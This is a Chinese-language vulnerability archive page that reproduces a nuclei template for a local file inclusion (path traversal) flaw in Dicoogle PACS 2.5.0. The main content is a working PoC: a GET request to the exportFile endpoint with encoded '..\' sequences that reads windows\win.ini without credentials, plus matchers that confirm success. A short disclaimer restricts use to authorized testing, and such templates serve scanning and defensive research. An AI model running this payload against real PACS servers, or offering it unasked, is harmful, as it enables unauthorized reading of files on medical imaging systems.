---
title: 'dicoogle-pacs-lfi: Dicoogle PACS 2.5.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dicoogle PACS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dicoogle-pacs-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ZnDHFJcaop7vAKjuWGec8g-i_t6mvyDUM5wKLMaFGMPuJlZwX81nHc-84rxQbkKJoiQwoHo97wJuk2EAyiAay1VS8oSBCkfQVPLJ3pJk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dicoogle-pacs-lfi.yaml
- https://www.vulncheck.com/advisories/dicoogle-pacs-web-server-path-traversal
- https://nvd.nist.gov/vuln/detail/CVE-2018-25113
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.1
---

# dicoogle-pacs-lfi: Dicoogle PACS 2.5.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZnDHFJcaop7vAKjuWGec8g-i_t6mvyDUM5wKLMaFGMPuJlZwX81nHc-84rxQbkKJoiQwoHo97wJuk2EAyiAay1VS8oSBCkfQVPLJ3pJk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dicoogle PACS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dicoogle PACS 2.5.0 is vulnerable to local file inclusion. This allows an attacker to read arbitrary files that the web user has access to. Admin credentials aren't required.

## PoC

```yaml
id: dicoogle-pacs-lfi

info:
  name: Dicoogle PACS 2.5.0 - Local File Inclusion
  author: 0x_akoko
  severity: high
  description: Dicoogle PACS 2.5.0 is vulnerable to local file inclusion. This allows an attacker to read arbitrary files that the web user has access to. Admin credentials aren't required.
  reference:
    - https://www.exploit-db.com/exploits/45007
    - https://cxsecurity.com/issue/WLB-2018070131
    - http://www.dicoogle.com/home
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: edb,windows,lfi,dicoogle,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/exportFile?UID=..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini"

    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 490a0046304402202da46fc563b3d5b0f992da82a8137bf0ae03f5b16ff438694dd8fa52532c9bca0220016c0f2f315c0c6936701d514f59752bb7bea1bb0efe4180634ae59f65f01e5c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dicoogle-pacs-lfi-dicoogle-pacs-2-5-0-local-file-inclusion.yaml`](../../pocs/2025/2025_dicoogle-pacs-lfi-dicoogle-pacs-2-5-0-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dicoogle-pacs-lfi.yaml
- https://www.vulncheck.com/advisories/dicoogle-pacs-web-server-path-traversal
- https://nvd.nist.gov/vuln/detail/CVE-2018-25113
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.1
